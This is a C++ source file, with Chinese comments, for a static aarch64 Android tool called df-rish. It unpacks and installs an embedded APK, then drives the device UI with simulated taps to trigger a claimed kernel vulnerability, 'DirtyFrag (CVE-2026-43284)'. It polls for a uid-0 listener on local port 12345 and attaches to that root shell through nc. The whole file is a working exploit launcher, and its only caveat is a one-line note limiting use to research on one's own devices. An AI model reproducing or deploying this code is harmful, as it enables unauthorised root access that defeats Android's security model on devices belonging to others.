// DirtyFrag-NDL-W00 · df-rish
// 零依赖静态 aarch64 Android 可执行文件：无 libc、无动态链接、无外部文件。
// 内嵌已签名的 DirtyFrag-root.apk（见 df_apk.S），运行时自解包安装并触发
// DirtyFrag (CVE-2026-43284)，随后接入 uid=0 root shell。
//
// 编译（仓库根目录执行）：clang++ -target aarch64-linux-android -nostdlib -static \
//   -fno-exceptions -fno-rtti -ffreestanding -fno-stack-protector -O2 \
//   -Wl,-e,_start -o device/df-rish device/df-rish.cpp device/df_apk.S
// 仅限自有设备安全研究使用。

typedef unsigned long ulong;
typedef unsigned long size_t;
typedef long ssize_t;

extern "C" {
extern const unsigned char df_apk_start[];
extern const unsigned char df_apk_end[];
char** environ;
}

enum {
  SYS_dup3 = 24, SYS_unlinkat = 35, SYS_faccessat = 48, SYS_fchmodat = 53,
  SYS_openat = 56, SYS_close = 57, SYS_pipe2 = 59, SYS_read = 63,
  SYS_write = 64, SYS_exit = 93, SYS_nanosleep = 101, SYS_clone = 220,
  SYS_execve = 221, SYS_wait4 = 260
};
enum { O_RDONLY = 0, O_WRONLY = 1, O_CREAT = 0100, O_TRUNC = 01000, AT_FDCWD = -100 };

static long sys6(long n, long a0, long a1, long a2, long a3, long a4, long a5) {
  register long x8 asm("x8") = n;
  register long x0 asm("x0") = a0;
  register long x1 asm("x1") = a1;
  register long x2 asm("x2") = a2;
  register long x3 asm("x3") = a3;
  register long x4 asm("x4") = a4;
  register long x5 asm("x5") = a5;
  asm volatile("svc #0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5) : "memory");
  return x0;
}
#define SYSCALL(n, a0, a1, a2) sys6((n), (long)(a0), (long)(a1), (long)(a2), 0, 0, 0)

extern "C" size_t strlen(const char* s) { size_t n = 0; while (s[n]) ++n; return n; }
extern "C" void* memcpy(void* d, const void* s, size_t n) {
  unsigned char* dst = (unsigned char*)d; const unsigned char* src = (const unsigned char*)s;
  for (size_t i = 0; i < n; ++i) dst[i] = src[i];
  return d;
}
extern "C" void* memset(void* d, int c, size_t n) {
  unsigned char* dst = (unsigned char*)d;
  for (size_t i = 0; i < n; ++i) dst[i] = (unsigned char)c;
  return d;
}
extern "C" int memcmp(const void* a, const void* b, size_t n) {
  const unsigned char* x = (const unsigned char*)a; const unsigned char* y = (const unsigned char*)b;
  for (size_t i = 0; i < n; ++i) if (x[i] != y[i]) return x[i] - y[i];
  return 0;
}
extern "C" int strcmp(const char* a, const char* b) {
  while (*a && *a == *b) { ++a; ++b; }
  return (unsigned char)*a - (unsigned char)*b;
}

static void puts(const char* s) { SYSCALL(SYS_write, 1, s, strlen(s)); }
static void puti(long v) {
  char buf[24]; int i = 24;
  if (v < 0) { SYSCALL(SYS_write, 1, "-", 1); v = -v; }
  do { buf[--i] = char('0' + (v % 10)); v /= 10; } while (v);
  SYSCALL(SYS_write, 1, buf + i, 24 - i);
}
static char* itoa(long v, char* out) {
  char tmp[24]; int i = 24;
  do { tmp[--i] = char('0' + (v % 10)); v /= 10; } while (v);
  size_t n = 24 - i; memcpy(out, tmp + i, n); out[n] = 0;
  return out + n;
}
static const char* find_str(const char* hay, const char* needle) {
  size_t nl = strlen(needle);
  for (const char* p = hay; *p; ++p) if (memcmp(p, needle, nl) == 0) return p;
  return 0;
}
static void sleep_ms(long ms) {
  struct Timespec { long tv_sec; long tv_nsec; } ts;
  ts.tv_sec = ms / 1000; ts.tv_nsec = (ms % 1000) * 1000000L;
  SYSCALL(SYS_nanosleep, &ts, 0, 0);
}
static int exec_tool(const char* path, char* const argv[], int out_fd) {
  long pid = SYSCALL(SYS_clone, 0, 0, 0); // SIGCHLD = 17 is not needed for wait4
  if (pid < 0) return -1;
  if (pid == 0) {
    if (out_fd >= 0) { SYSCALL(SYS_dup3, out_fd, 1, 0); SYSCALL(SYS_close, out_fd, 0, 0); }
    SYSCALL(SYS_execve, path, argv, environ);
    SYSCALL(SYS_exit, 127, 0, 0);
  }
  int st = 0;
  SYSCALL(SYS_wait4, pid, &st, 0);
  return (st & 0xff00) ? 1 : (st & 0xff);
}
static int run_quiet(const char* path, char* const argv[]) {
  long fd = SYSCALL(SYS_openat, AT_FDCWD, "/dev/null", O_WRONLY);
  int rc = exec_tool(path, argv, fd >= 0 ? (int)fd : -1);
  if (fd >= 0) SYSCALL(SYS_close, fd, 0, 0);
  return rc;
}
static int slurp(const char* path, char* buf, size_t cap) {
  long fd = SYSCALL(SYS_openat, AT_FDCWD, path, O_RDONLY);
  if (fd < 0) return -1;
  size_t n = 0;
  while (n + 1 < cap) {
    long r = SYSCALL(SYS_read, fd, buf + n, cap - 1 - n);
    if (r <= 0) break;
    n += (size_t)r;
  }
  SYSCALL(SYS_close, fd, 0, 0);
  buf[n] = 0;
  return (int)n;
}

static bool listening() {
  static char buf[32768];
  const char* files[2] = { "/proc/net/tcp", "/proc/net/tcp6" };
  for (int f = 0; f < 2; ++f) {
    if (slurp((char*)files[f], buf, sizeof(buf)) < 0) continue;
    char* line = buf;
    while (*line) {
      char* end = line;
      while (*end && *end != '\n') ++end;
      if (*end) *end = 0;
      // fields: 0 sl, 1 local, 2 rem, 3 st, 4 tx:rx, 5 tr:tm, 6 retrnsmt, 7 uid
      const char* col[8]; int c = 0;
      char* p = line;
      while (*p && c < 8) {
        while (*p == ' ' || *p == '\t') ++p;
        col[c++] = p;
        while (*p && *p != ' ' && *p != '\t') ++p;
        if (*p) *p++ = 0;
      }
      if (c == 8 && memcmp(col[3], "0A", 2) == 0 && memcmp(col[7], "0", 2) == 0 &&
          strlen(col[1]) > 5 && memcmp(col[1] + strlen(col[1]) - 5, ":3039", 5) == 0)
        return true;
      line = end + 1;
    }
  }
  return false;
}

static bool app_installed() {
  char* av[] = { (char*)"/system/bin/pm", (char*)"path", (char*)"df.root", 0 };
  return run_quiet(av[0], av) == 0;
}

static int install_apk() {
  if (app_installed()) return 0;
  const char* tmp = "/data/local/tmp/df-root.apk";
  long fd = sys6(SYS_openat, AT_FDCWD, (long)tmp, O_WRONLY | O_CREAT | O_TRUNC, 0644, 0, 0);
  if (fd < 0) { puts("[!] 无法写入 /data/local/tmp/df-root.apk\n"); return 22; }
  size_t len = (size_t)(df_apk_end - df_apk_start);
  size_t off = 0;
  while (off < len) {
    long w = SYSCALL(SYS_write, fd, df_apk_start + off, len - off);
    if (w <= 0) break;
    off += (size_t)w;
  }
  SYSCALL(SYS_close, fd, 0, 0);
  sys6(SYS_fchmodat, AT_FDCWD, (long)tmp, 0644, 0, 0, 0);
  puts("[*] 解包内嵌 APK 并安装 df.root …\n");
  char* av[] = { (char*)"/system/bin/pm", (char*)"install", (char*)"-r", (char*)tmp, 0 };
  int rc = exec_tool(av[0], av, -1);
  SYSCALL(SYS_unlinkat, AT_FDCWD, tmp, 0);
  if (rc != 0 || !app_installed()) {
    puts("[!] 自动安装失败；若已装过不同签名的 df.root，请先 pm uninstall df.root\n");
    return 24;
  }
  puts("[+] df.root 已就绪（无需外部文件）\n");
  return 0;
}

static bool df_guard_present() {
  return sys6(SYS_faccessat, AT_FDCWD, (long)"/dev/df", 0, 0, 0, 0) == 0;
}

static int trigger() {
  char* wk[] = { (char*)"/system/bin/input", (char*)"keyevent", (char*)"KEYCODE_WAKEUP", 0 };
  run_quiet(wk[0], wk);
  sleep_ms(500);

  // 读取 wm size 输出，优先 Override size，再 Physical size
  long pfd[2];
  if (SYSCALL(SYS_pipe2, pfd, 0, 0) == 0) {
    long pid = SYSCALL(SYS_clone, 0, 0, 0);
    if (pid == 0) {
      SYSCALL(SYS_dup3, pfd[1], 1, 0);
      SYSCALL(SYS_close, pfd[0], 0, 0);
      SYSCALL(SYS_close, pfd[1], 0, 0);
      char* av[] = { (char*)"/system/bin/wm", (char*)"size", 0 };
      SYSCALL(SYS_execve, av[0], av, environ);
      SYSCALL(SYS_exit, 127, 0, 0);
    }
    SYSCALL(SYS_close, pfd[1], 0, 0);
    char out[1024]; size_t n = 0;
    while (n + 1 < sizeof(out)) {
      long r = SYSCALL(SYS_read, pfd[0], out + n, sizeof(out) - 1 - n);
      if (r <= 0) break;
      n += (size_t)r;
    }
    out[n] = 0;
    SYSCALL(SYS_close, pfd[0], 0, 0);
    SYSCALL(SYS_wait4, pid, 0, 0);
    const char* ov = find_str(out, "Override size:");
    const char* ph = find_str(out, "Physical size:");
    const char* sz = ov ? ov : ph;
    if (sz) {
      sz += (ov ? 14 : 14);
      while (*sz == ' ') ++sz;
      long w = 0, h = 0; int phase = 0;
      for (const char* p = sz; *p; ++p) {
        if (*p >= '0' && *p <= '9') {
          if (phase == 0) w = w * 10 + (*p - '0');
          else if (phase == 1) h = h * 10 + (*p - '0');
        } else if (*p == 'x') { phase = 1; }
        else if (phase == 1) { break; }
      }
      if (w > 0 && h > 0) {
        char xs[16], ys[16];
        itoa(w * 600 / 1200, xs);
        itoa(h * 1752 / 1920, ys);
        char* tap1[] = { (char*)"/system/bin/input", (char*)"tap", xs, ys, 0 };
        char* tap2[] = { (char*)"/system/bin/input", (char*)"tap", xs, ys, 0 };
        char* st[] = { (char*)"/system/bin/am", (char*)"start", (char*)"-n", (char*)"df.root/.MainActivity", 0 };
        if (exec_tool(st[0], st, -1) != 0) return 14;
        sleep_ms(2000);
        exec_tool(tap1[0], tap1, -1);
        sleep_ms(1400);
        exec_tool(tap2[0], tap2, -1);
        for (int i = 0; i < 30; ++i) {
          if (listening()) return 0;
          sleep_ms(500);
        }
        return 13;
      }
    }
  }
  // 回退：默认 1200x1920 坐标
  char* st[] = { (char*)"/system/bin/am", (char*)"start", (char*)"-n", (char*)"df.root/.MainActivity", 0 };
  if (exec_tool(st[0], st, -1) != 0) return 14;
  sleep_ms(2000);
  char* tap[] = { (char*)"/system/bin/input", (char*)"tap", (char*)"600", (char*)"1752", 0 };
  exec_tool(tap[0], tap, -1);
  sleep_ms(1400);
  exec_tool(tap[0], tap, -1);
  for (int i = 0; i < 30; ++i) {
    if (listening()) return 0;
    sleep_ms(500);
  }
  return 13;
}

static int run_root_command(const char* cmd) {
  long pfd[2];
  if (SYSCALL(SYS_pipe2, pfd, 0, 0) < 0) return 1;
  long pid = SYSCALL(SYS_clone, 0, 0, 0);
  if (pid == 0) {
    SYSCALL(SYS_dup3, pfd[0], 0, 0);
    SYSCALL(SYS_close, pfd[0], 0, 0);
    SYSCALL(SYS_close, pfd[1], 0, 0);
    char* av[] = { (char*)"/system/bin/nc", (char*)"-w", (char*)"8",
                   (char*)"127.0.0.1", (char*)"12345", 0 };
    SYSCALL(SYS_execve, av[0], av, environ);
    SYSCALL(SYS_exit, 127, 0, 0);
  }
  SYSCALL(SYS_close, pfd[0], 0, 0);
  char buf[4096];
  size_t n = strlen(cmd);
  if (n < sizeof(buf) - 8) {
    memcpy(buf, cmd, n); memcpy(buf + n, "\nexit\n", 6);
    SYSCALL(SYS_write, pfd[1], buf, n + 6);
  }
  SYSCALL(SYS_close, pfd[1], 0, 0);
  int st = 0;
  SYSCALL(SYS_wait4, pid, &st, 0);
  return 0;
}

static int run_local_command(const char* cmd) {
  char* av[] = { (char*)"/system/bin/sh", (char*)"-c", (char*)cmd, 0 };
  return exec_tool(av[0], av, -1);
}

static int is_root() {
  char buf[64];
  if (slurp("/proc/self/status", buf, sizeof(buf)) < 0) return 0;
  const char* p = find_str(buf, "Uid:");
  if (!p) return 0;
  p += 4;
  while (*p == ' ' || *p == '\t') ++p;
  return *p == '0' && p[1] == ' ';
}

static void show_status() {
  puts("uid: "); char u[16]; itoa(is_root() ? 0 : 2000, u); puts(u); puts("\n");
  puts(listening() ? "[+] root shell 已监听 127.0.0.1:12345 (uid=0)\n"
                   : "[-] 127.0.0.1:12345 无 uid=0 监听\n");
  if (df_guard_present())
    puts("[*] /dev/df 已存在：本次开机触发次数已用尽，需重启\n");
  else
    puts("[*] /dev/df 不存在：本次开机尚未触发\n");
  if (!app_installed()) puts("[!] df.root 未安装（运行时会自动安装内嵌 APK）\n");
}

static void show_help() {
  puts("用法：df-rish [命令 | --status | --help]\n"
       "  ./rish -c '/data/local/tmp/df-rish'                 自动安装+触发+进 root shell\n"
       "  ./rish -c '/data/local/tmp/df-rish \"id; getenforce\"'  执行命令后退出\n"
       "  ./rish -c '/data/local/tmp/df-rish --status'         仅查看状态\n");
}

int main(int argc, char** argv) {
  if (argc > 1 && (strcmp(argv[1], "--help") == 0 || strcmp(argv[1], "-h") == 0)) { show_help(); return 0; }
  if (argc > 1 && (strcmp(argv[1], "--status") == 0 || strcmp(argv[1], "-s") == 0)) { show_status(); return 0; }

  if (is_root()) {
    if (argc > 1) return run_local_command(argv[1]);
    puts("[*] 当前已是 uid=0 root shell，直接输入命令即可。\n");
    return 0;
  }

  if (listening()) {
    puts("[*] 已检测到 uid=0 root shell 监听 127.0.0.1:12345\n");
  } else {
    puts("[*] 未发现监听，尝试触发 DirtyFrag …\n");
    if (df_guard_present()) {
      puts("[!] /dev/df 已存在：本次开机已触发过，请重启手机并解锁屏幕。\n");
      return 2;
    }
    int rc = install_apk();
    if (rc) return rc;
    rc = trigger();
    if (rc != 0) {
      puts(rc == 13 ? "[!] 15 秒内未监听到 12345；请确认屏幕已解锁且未被弹窗遮挡。\n"
                    : "[!] 触发失败，请检查 df.root 安装与签名。\n");
      return 5;
    }
    puts("[+] 触发成功：uid=0 root shell 已就绪（SELinux 仍 Enforcing）\n");
  }

  if (argc > 1) return run_root_command(argv[1]);
  puts("[*] 进入 root shell（输入 exit 退出）\n");
  char* av[] = { (char*)"/system/bin/nc", (char*)"127.0.0.1", (char*)"12345", 0 };
  SYSCALL(SYS_execve, av[0], av, environ);
  puts("[!] exec nc 失败\n");
  return 1;
}

extern "C" void _start(void) {
  ulong sp;
  asm volatile("mov %0, sp" : "=r"(sp));
  int argc = (int)*(ulong*)sp;
  char** argv = (char**)(sp + sizeof(ulong));
  environ = argv + argc + 1;
  int rc = main(argc, argv);
  SYSCALL(SYS_exit, rc, 0, 0);
  for (;;) {}
}
